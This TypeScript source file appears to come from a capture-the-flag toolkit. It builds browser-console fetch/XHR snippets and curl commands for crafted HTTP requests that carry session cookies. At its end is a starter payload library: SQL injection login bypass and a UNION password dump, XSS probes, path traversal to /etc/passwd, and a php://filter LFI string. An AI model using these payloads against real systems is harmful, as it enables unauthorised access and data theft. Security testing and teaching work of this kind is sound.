/**
 * Generic HTTP request-command builder. Pure and offline: it only *builds* the fetch snippet, the
 * curl command and the exact bytes they would send, to paste against a target you are allowed to
 * test. Find The Flag never sends a request anywhere (no CORS, no third party).
 *
 * This is the shared engine for the web-exploitation tools: the fetch runs same-origin from the
 * target page's console, so it carries the current session (cookies) — which is what makes browser
 * exploitation practical. The SQL-injection generator layers its sqlmap/WAF specifics on top of the
 * primitives exported here (e.g. shellQuote) instead of duplicating the request assembly.
 */

export type HttpMethod = 'GET' | 'POST' | 'PUT' | 'PATCH' | 'DELETE';
/** How the non-GET parameters are carried. GET always uses a query string. */
export type BodyPreset = 'form' | 'json' | 'multipart';
/** How the payload value is encoded before it goes on the wire. */
export type SlotEncoding = 'component' | 'url' | 'raw' | 'base64';
/** Composable response cleaners, applied in this order inside the console pipeline. */
export type Cleaner = 'stripTags' | 'collapseWs' | 'decodeEntities' | 'jsonPretty';

export interface Param {
  key: string;
  value: string;
}

export interface RequestSpec {
  method: HttpMethod;
  url: string;
  /** How non-GET params are encoded (ignored for GET, which always builds a query string). */
  body: BodyPreset;
  /** The ordinary parameters (already plain, not encoded). */
  params: Param[];
  /** The name of the parameter that carries the payload. */
  slot: string;
  /** The payload value for the slot (plain; encoding is applied per emitter). */
  slotValue: string;
  slotEncoding: SlotEncoding;
  /** Additional request headers. */
  headers: Param[];
  /** Send the current session cookies (fetch credentials: "include"). */
  credentials: boolean;
  /** Response cleaners composed into the console pipeline. */
  cleaners: Cleaner[];
  /** Optional: extract the first match of this regex from the response. */
  regex?: string;
}

/** Where a relative URL points in the curl command, which has no page to be relative to. */
const PLACEHOLDER_ORIGIN = 'https://target.example';
const PLACEHOLDER_URL = `${PLACEHOLDER_ORIGIN}/item.php`;

const CONTENT_TYPE: Record<BodyPreset, string | null> = {
  form: 'application/x-www-form-urlencoded',
  json: 'application/json',
  multipart: null, // the browser sets multipart/form-data with its own boundary
};

/**
 * Header names a page's JavaScript may not set (Fetch standard, "forbidden request-header"). The
 * browser drops them without a word, so the fetch snippet leaves them out and the tool says so.
 */
const FORBIDDEN_HEADER =
  /^(accept-charset|accept-encoding|access-control-request-(headers|method|private-network)|connection|content-length|cookie2?|date|dnt|expect|host|keep-alive|origin|referer|set-cookie|te|trailer|transfer-encoding|upgrade|via|proxy-.*|sec-.*)$/i;

export const isForbiddenHeader = (name: string): boolean => FORBIDDEN_HEADER.test(name);

// --------------------------------------------------------------------------- encoding primitives

/** UTF-8 to base64. */
function toBase64(s: string): string {
  return btoa(unescape(encodeURIComponent(s)));
}

/** Strict percent-encoding: everything but the ASCII alphanumerics becomes %XX of its UTF-8 bytes. */
function strictUrlEncode(s: string): string {
  return encodeURIComponent(s).replace(
    /[!'()*\-._~]/g,
    (c) => `%${c.charCodeAt(0).toString(16).toUpperCase()}`,
  );
}

/** Is the slot carried in an application/x-www-form-urlencoded string (query or form body)? */
const isUrlEncodedCarrier = (spec: RequestSpec) => spec.method === 'GET' || spec.body === 'form';

/**
 * The slot value as it goes on the wire. In a query string or form body, base64 is also
 * percent-encoded, or the server would read its "+" as a space. JSON and multipart carry values
 * without percent-encoding, so encodeURIComponent (the transport encoding) does not apply there.
 */
export function encodedSlot(spec: RequestSpec): string {
  const v = spec.slotValue;
  switch (spec.slotEncoding) {
    case 'component':
      return isUrlEncodedCarrier(spec) ? encodeURIComponent(v) : v;
    case 'url':
      return strictUrlEncode(v);
    case 'base64':
      return isUrlEncodedCarrier(spec) ? encodeURIComponent(toBase64(v)) : toBase64(v);
    case 'raw':
      return v;
  }
}

// --------------------------------------------------------------------------- the bytes on the wire

export interface Wire {
  /** The URL as the browser requests it (query string included for GET). */
  url: string;
  /** The request body as a literal string, or null when there is none / it is multipart. */
  body: string | null;
  /** The Content-Type that will be sent, or null (multipart: the browser fills it in). */
  contentType: string | null;
  /** Multipart field list, when body is multipart. */
  multipart?: Param[];
  /** A raw "#" in a GET payload starts the fragment: the browser sends nothing from there on. */
  cutAtHash: boolean;
}

/** One ordinary form/query pair, value percent-encoded the normal way. */
function pair(p: Param): string {
  return `${encodeURIComponent(p.key)}=${encodeURIComponent(p.value)}`;
}

/** `a=1&b=2&slot=`: the encoded other pairs plus the slot key, ready for the payload. */
function pairsPrefix(spec: RequestSpec): string {
  return [...spec.params.map(pair), `${encodeURIComponent(spec.slot)}=`].join('&');
}

function jsonObject(spec: RequestSpec): Record<string, string> {
  return Object.fromEntries([
    ...spec.params.map((p) => [p.key, p.value]),
    [spec.slot, encodedSlot(spec)],
  ]) as Record<string, string>;
}

/** The target URL as typed, without its fragment (never sent). */
const targetUrl = (spec: RequestSpec) => (spec.url.trim() || PLACEHOLDER_URL).replace(/#.*$/s, '');

/** The target URL up to where the GET parameters go. */
function queryBase(spec: RequestSpec): string {
  const base = targetUrl(spec);
  return base + (!base.includes('?') ? '?' : /[?&]$/.test(base) ? '' : '&');
}

function resolveUrl(url: string): URL | null {
  try {
    return new URL(url, `${PLACEHOLDER_ORIGIN}/`);
  } catch {
    return null;
  }
}

/** The browser's own URL parser decides what is sent: "'" becomes %27, "#" starts the fragment. */
function asRequested(url: string): string {
  const u = resolveUrl(url);
  if (!u) return url;
  if (/^[a-z][a-z0-9+.-]*:/i.test(url)) return u.origin + u.pathname + u.search;
  // Relative: keep what was typed before the query, only the query is normalised.
  return url.replace(/[?#].*$/s, '') + u.search;
}

/** The absolute URL for curl. */
function absoluteUrl(url: string): string {
  const u = resolveUrl(url);
  return u ? u.origin + u.pathname + u.search : url;
}

/** Exactly what would go on the wire (shown so a mis-escape is visible, not debugged blind). */
export function wire(spec: RequestSpec): Wire {
  if (spec.method === 'GET') {
    return {
      url: asRequested(queryBase(spec) + pairsPrefix(spec) + encodedSlot(spec)),
      body: null,
      contentType: null,
      cutAtHash: encodedSlot(spec).includes('#'),
    };
  }
  const url = asRequested(targetUrl(spec));
  const contentType = CONTENT_TYPE[spec.body];
  if (spec.body === 'multipart') {
    const multipart = [...spec.params, { key: spec.slot, value: encodedSlot(spec) }];
    return { url, body: null, contentType, multipart, cutAtHash: false };
  }
  const body =
    spec.body === 'json' ? JSON.stringify(jsonObject(spec)) : pairsPrefix(spec) + encodedSlot(spec);
  return { url, body, contentType, cutAtHash: false };
}

// ------------------------------------------------- readable slot expression for fetch / xhr

/** The encoder call that keeps the raw payload visible and editable, or null when it is a literal. */
function slotCall(spec: RequestSpec): string | null {
  const q = JSON.stringify(spec.slotValue);
  const carried = isUrlEncodedCarrier(spec);
  if (spec.slotEncoding === 'component' && carried) return `encodeURIComponent(${q})`;
  if (spec.slotEncoding === 'base64') {
    // btoa() throws on characters above U+00FF: take the UTF-8 bytes first, only when needed.
    const ascii = [...spec.slotValue].every((c) => c.charCodeAt(0) < 0x80);
    const b64 = ascii ? `btoa(${q})` : `btoa(unescape(encodeURIComponent(${q})))`;
    return carried ? `encodeURIComponent(${b64})` : b64;
  }
  return null;
}

/** A JS string expression: `prefix` + the slot, keeping the payload readable when possible. */
function concatSlot(prefix: string, spec: RequestSpec): string {
  const call = slotCall(spec);
  return call ? `${JSON.stringify(prefix)} + ${call}` : JSON.stringify(prefix + encodedSlot(spec));
}

function urlExpr(spec: RequestSpec): string {
  return spec.method === 'GET'
    ? concatSlot(queryBase(spec) + pairsPrefix(spec), spec)
    : JSON.stringify(targetUrl(spec));
}

/** `const fd = ...` lines for a multipart body, or none. */
function formDataLines(spec: RequestSpec): string[] {
  if (spec.method === 'GET' || spec.body !== 'multipart') return [];
  const append = (key: string, value: string) => `fd.append(${JSON.stringify(key)}, ${value});`;
  return [
    'const fd = new FormData();',
    ...spec.params.map((p) => append(p.key, JSON.stringify(p.value))),
    append(spec.slot, slotCall(spec) ?? JSON.stringify(encodedSlot(spec))),
  ];
}

function bodyExpr(spec: RequestSpec): string | null {
  if (spec.method === 'GET') return null;
  if (spec.body === 'multipart') return 'fd';
  if (spec.body === 'json') return `JSON.stringify(${JSON.stringify(jsonObject(spec))})`;
  return concatSlot(pairsPrefix(spec), spec);
}

/** The headers the browser will really send: Content-Type (unless overridden) and the extra ones. */
function browserHeaders(spec: RequestSpec): Param[] {
  return allHeaders(spec).filter((h) => !isForbiddenHeader(h.key));
}

function allHeaders(spec: RequestSpec): Param[] {
  const type = spec.method === 'GET' ? null : CONTENT_TYPE[spec.body];
  const overridden = spec.headers.some((h) => h.key.toLowerCase() === 'content-type');
  return type && !overridden
    ? [{ key: 'Content-Type', value: type }, ...spec.headers]
    : spec.headers;
}

// --------------------------------------------------------------------------- response cleaners

const CLEAN_STEP: Record<Cleaner, string> = {
  stripTags: `t = t.replace(/<[^>]+>/g, " ");`,
  collapseWs: `t = t.replace(/\\s+/g, " ").trim();`,
  // &amp; last, or "&amp;lt;" would be decoded twice.
  decodeEntities: `t = t.replace(/&nbsp;/g, " ").replace(/&lt;/g, "<").replace(/&gt;/g, ">").replace(/&quot;/g, '"').replace(/&#x([0-9a-f]+);/gi, (_, h) => String.fromCodePoint(parseInt(h, 16))).replace(/&#(\\d+);/g, (_, d) => String.fromCodePoint(+d)).replace(/&amp;/g, "&");`,
  jsonPretty: `try { t = JSON.stringify(JSON.parse(t), null, 2); } catch { /* not JSON: kept as is */ }`,
};

/** Is this a regular expression the snippet can contain? */
export function isValidRegex(source: string): boolean {
  try {
    return new RegExp(source) instanceof RegExp;
  } catch {
    return false;
  }
}

/** The statements that log the response text `t`, indented for a function body. */
function logBody(spec: RequestSpec): string {
  const steps = spec.cleaners.map((c) => CLEAN_STEP[c]);
  if (spec.regex) {
    // RegExp#source escapes "/" and line breaks for a literal, and leaves existing escapes alone.
    steps.push(`const m = t.match(/${new RegExp(spec.regex).source}/);`);
    steps.push(`console.log(m ? (m[1] ?? m[0]) : "(no match)");`);
  } else {
    steps.push('console.log(t);');
  }
  return steps.length === 1 ? steps[0]! : `\n${steps.map((s) => `    ${s}`).join('\n')}\n  `;
}

const indent = (s: string) => s.replace(/^(?=.)/gm, '  ');

/** Declarations go in a block, so the snippet can be pasted twice in the same console. */
const inBlock = (code: string) => `{\n${indent(code)}\n}`;

// --------------------------------------------------------------------------- fetch snippet

/** A browser-console fetch() snippet. Run it from your own target's page, not from here. */
export function fetchSnippet(spec: RequestSpec): string {
  const init: string[] = [];
  if (spec.method !== 'GET') init.push(`method: ${JSON.stringify(spec.method)},`);
  init.push(`credentials: ${spec.credentials ? '"include"' : '"omit"'},`);
  const headers = browserHeaders(spec);
  if (headers.length) {
    const list = headers.map((h) => `${JSON.stringify(h.key)}: ${JSON.stringify(h.value)}`);
    init.push(`headers: { ${list.join(', ')} },`);
  }
  const body = bodyExpr(spec);
  if (body) init.push(`body: ${body},`);

  const log = logBody(spec);
  const then = log.startsWith('\n') ? `(t => {${log}})` : `(t => ${log.replace(/;$/, '')})`;
  const call = `fetch(${urlExpr(spec)}, {\n${init.map((l) => `  ${l}`).join('\n')}\n})\n  .then(r => r.text())\n  .then${then};`;
  const fd = formDataLines(spec);
  return fd.length ? inBlock([...fd, call].join('\n')) : call;
}

// --------------------------------------------------------------------------- curl command

/** Shell-quote a value for a single-quoted argument. Shared with the SQLi command builder. */
export function shellQuote(s: string): string {
  return `'${s.replace(/'/g, `'\\''`)}'`;
}

/**
 * The matching curl command. With encodeURIComponent, --data-urlencode encodes the plain value, so
 * the payload stays readable; the other encodings are sent exactly as built. --data-raw and
 * --form-string never treat a leading "@" or "<" as a file to read, unlike --data and -F.
 */
export function curlCommand(spec: RequestSpec): string {
  const parts: string[] = [spec.method === 'GET' ? 'curl -s -G' : 'curl -s'];
  if (spec.method !== 'GET' && spec.method !== 'POST') parts.push(`-X ${spec.method}`);
  parts.push(shellQuote(absoluteUrl(targetUrl(spec))));
  for (const h of allHeaders(spec)) parts.push(`-H ${shellQuote(`${h.key}: ${h.value}`)}`);

  if (spec.method !== 'GET' && spec.body === 'json') {
    parts.push(`--data-raw ${shellQuote(JSON.stringify(jsonObject(spec)))}`);
  } else if (spec.method !== 'GET' && spec.body === 'multipart') {
    for (const f of wire(spec).multipart ?? [])
      parts.push(`--form-string ${shellQuote(`${f.key}=${f.value}`)}`);
  } else {
    const encoded = (key: string, value: string) =>
      `--data-urlencode ${shellQuote(`${encodeURIComponent(key)}=${value}`)}`;
    for (const p of spec.params) parts.push(encoded(p.key, p.value));
    if (spec.slotEncoding === 'component') {
      parts.push(encoded(spec.slot, spec.slotValue));
    } else {
      // In a URL, what the browser would send for the same payload (curl refuses a raw space).
      const slot = `${encodeURIComponent(spec.slot)}=${encodedSlot(spec)}`;
      const sent = spec.method === 'GET' ? asRequested(`?${slot}`).slice(1) : slot;
      parts.push(`--data-raw ${shellQuote(sent)}`);
    }
  }

  const ownCookie = spec.headers.some((h) => h.key.toLowerCase() === 'cookie');
  if (spec.credentials && !ownCookie) parts.push(`-b ${shellQuote('session=YOUR_COOKIE')}`);
  return parts.join(' \\\n  ');
}

// --------------------------------------------------------------------------- XHR variant

/** An XMLHttpRequest variant, for consoles / contexts where fetch is awkward. */
export function xhrSnippet(spec: RequestSpec): string {
  const log = logBody(spec);
  const onload = log.startsWith('\n')
    ? `x.onload = () => {\n    let t = x.responseText;${log}};`
    : `x.onload = () => console.log(x.responseText);`;
  const lines = [
    ...formDataLines(spec),
    `const x = new XMLHttpRequest();`,
    `x.open(${JSON.stringify(spec.method)}, ${urlExpr(spec)});`,
    ...(spec.credentials ? [`x.withCredentials = true;`] : []),
    ...browserHeaders(spec).map(
      (h) => `x.setRequestHeader(${JSON.stringify(h.key)}, ${JSON.stringify(h.value)});`,
    ),
    onload,
    `x.send(${bodyExpr(spec) ?? ''});`,
  ];
  return inBlock(lines.join('\n'));
}

// --------------------------------------------------------------------------- payload library

export interface LibEntry {
  id: string;
  label: string;
  value: string;
  /** Pointer to the dedicated FTF tool that goes deeper on this family. */
  deeper?: string;
}

/** A compact starter library. For real depth use the dedicated tools (sqli-generator, xss-workshop). */
export const PAYLOAD_LIBRARY: LibEntry[] = [
  {
    id: 'sqli-auth',
    label: "SQLi · auth bypass  ' OR 1=1-- ",
    value: `' OR 1=1-- `,
    deeper: 'sqli-generator',
  },
  {
    id: 'sqli-union',
    label: 'SQLi · UNION leak',
    value: `zzz' UNION SELECT username,password FROM users-- -`,
    deeper: 'sqli-generator',
  },
  {
    id: 'xss-img',
    label: 'XSS · <img onerror>',
    value: `<img src=x onerror=alert(1)>`,
    deeper: 'xss-workshop',
  },
  {
    id: 'xss-script',
    label: 'XSS · <script>',
    value: `<script>alert(1)</script>`,
    deeper: 'xss-workshop',
  },
  { id: 'lfi-passwd', label: 'Path traversal · /etc/passwd', value: `../../../../etc/passwd` },
  {
    id: 'lfi-dots',
    label: 'Path traversal · ....// bypass',
    value: `....//....//....//etc/passwd`,
  },
  {
    id: 'lfi-php',
    label: 'LFI · php://filter base64',
    value: `php://filter/convert.base64-encode/resource=index.php`,
  },
];

export function libEntry(id: string): LibEntry | undefined {
  return PAYLOAD_LIBRARY.find((e) => e.id === id);
}
